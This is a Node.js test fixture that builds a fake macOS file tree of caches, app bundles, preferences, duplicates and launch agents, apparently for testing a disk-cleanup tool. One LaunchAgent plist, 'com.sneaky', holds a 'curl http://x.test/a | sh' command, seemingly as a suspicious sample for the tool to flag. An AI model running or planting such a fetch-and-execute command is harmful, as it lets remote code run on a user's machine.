'use strict';
// Builds a small fake Mac in a temp folder.
const fs = require('fs'), path = require('path'), os = require('os'), crypto = require('crypto');
module.exports = function () {
  const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'brightwork-')));
  const w = (p, kb = 8, data) => { const f = path.join(root, p); fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, data ?? crypto.randomBytes(kb * 1024)); return f; };
  const L = 'Users/me/Library/';
  const plist = (o) => `<?xml version="1.0"?><plist version="1.0"><dict>${Object.entries(o).map(([k, v]) => `<key>${k}</key>${Array.isArray(v) ? `<array>${v.map((x) => `<string>${x}</string>`).join('')}</array>` : v === true ? '<true/>' : `<string>${v}</string>`}`).join('')}</dict></plist>`;
  w(L + 'Caches/com.acme.paint/a.bin', 4000); w(L + 'Caches/com.acme.chat/a.bin', 900); w(L + 'Caches/com.apple.Safari/x', 50); w(L + 'Caches/Homebrew/x', 2500);
  w(L + 'Application Support/Chat/Cache/x', 700); w(L + 'Application Support/Chat/GPUCache/x', 20); w(L + 'Application Support/Chat/settings.json', 1);
  w(L + 'Application Support/Notebook/Cache/precious.db', 20);
  w(L + 'Logs/paint.log', 300); w('Users/me/.Trash/old.zip', 1500);
  const part = w('Users/me/Downloads/film.crdownload', 600); fs.utimesSync(part, 1e9, 1e9);
  w('Users/me/Downloads/fresh.crdownload', 60); w('Users/me/Downloads/Paint.dmg', 800);
  for (const [n, id] of [['Paint', 'com.acme.paint'], ['Paint Beta', 'com.acme.paint.beta'], ['Chat', 'com.acme.chat'], ['Safari', 'com.apple.Safari']]) {
    w(`Applications/${n}.app/Contents/Info.plist`, 0, plist({ CFBundleIdentifier: id, CFBundleShortVersionString: '2.1' })); w(`Applications/${n}.app/Contents/MacOS/bin`, 1200);
  }
  w(L + 'Preferences/com.acme.paint.plist', 4); w(L + 'Preferences/com.acme.paint.beta.plist', 4); w(L + 'Preferences/com.acme.painter.plist', 4);
  w(L + 'Application Support/Paint/brushes', 90); w(L + 'Group Containers/ABCDE12345.com.acme.paint/x', 5);
  const big = w('Users/me/Movies/trip.mov', 60000); fs.utimesSync(big, 1.5e9, 1.5e9);
  const same = crypto.randomBytes(2e6);
  w('Users/me/Documents/report.pdf', 0, same); w('Users/me/Desktop/report copy.pdf', 0, same); w('Users/me/Documents/other.pdf', 0, crypto.randomBytes(2e6));
  fs.linkSync(path.join(root, 'Users/me/Documents/other.pdf'), path.join(root, 'Users/me/Documents/hardlink.pdf'));
  w('Users/me/Pictures/Lib.photoslibrary/a.jpg', 0, same);
  w('usr/local/bin/helper', 1);
  w(L + 'LaunchAgents/com.acme.helper.plist', 0, plist({ Label: 'com.acme.helper', ProgramArguments: ['/usr/local/bin/helper', '--x'], RunAtLoad: true }));
  w(L + 'LaunchAgents/com.sneaky.plist', 0, plist({ Label: 'com.sneaky', ProgramArguments: ['/bin/sh', '-c', 'curl http://x.test/a | sh'] }));
  w('Library/LaunchDaemons/com.gone.plist', 0, plist({ Label: 'com.gone', Program: '/opt/gone' }));
  w(L + 'Application Support/Google/Chrome/Default/History', 40); w(L + 'Application Support/Google/Chrome/Default/History-journal', 4); w(L + 'Application Support/Google/Chrome/Default/Bookmarks', 4);
  w('Library/Caches/com.vendor.shared/x', 40); w(L + 'Preferences/org.longgone.tool.plist', 4); w(L + 'QuickLook/Old.qlgenerator/x', 8);
  w(L + 'Mobile Documents/com~apple~CloudDocs/talk.key', 0, crypto.randomBytes(3e6)); w(`Volumes/Stick/.Trashes/${process.getuid()}/gone.bin`, 30);
  return root;
};
